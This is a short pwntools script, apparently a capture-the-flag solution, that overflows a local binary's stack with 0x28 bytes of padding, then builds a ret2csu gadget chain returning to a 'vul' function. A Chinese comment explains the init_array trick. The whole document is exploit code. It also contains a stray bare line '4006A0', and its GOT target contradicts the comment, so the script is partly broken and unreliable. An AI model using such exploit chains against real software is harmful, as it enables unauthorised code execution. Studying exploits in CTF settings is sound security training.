from pwn import*
context(os='linux',arch='amd64',log_level='debug')
p=process('./1')

elf=ELF('./1')

gadget1=0x401202
gadget2=0x401118
rbx=0
rbp=1
4006A0
'''init_array_start函数的指针来跳过call 函数是ELF程序的一个初始化函数，运行它不会对栈空间造成影响，可以说是用于跳过call指令的最佳选择
构造payload进行溢出，返回结果直接到vul函数的上'''
r12=elf.got['__libc_start_call_main']
r13=3
r14=3
r15=3
offset=0x28
vul_addr=elf.symbols['vul']
payload=b'a'*offset+p64(gadget1)+p64(rbx)+p64(rbp)+p64(r12)+p64(r13)+p64(r14)+p64(r15)+p64(gadget2)+b'a'*0x38+p64(vul_addr)

p.sendline(payload)
p.interactive()

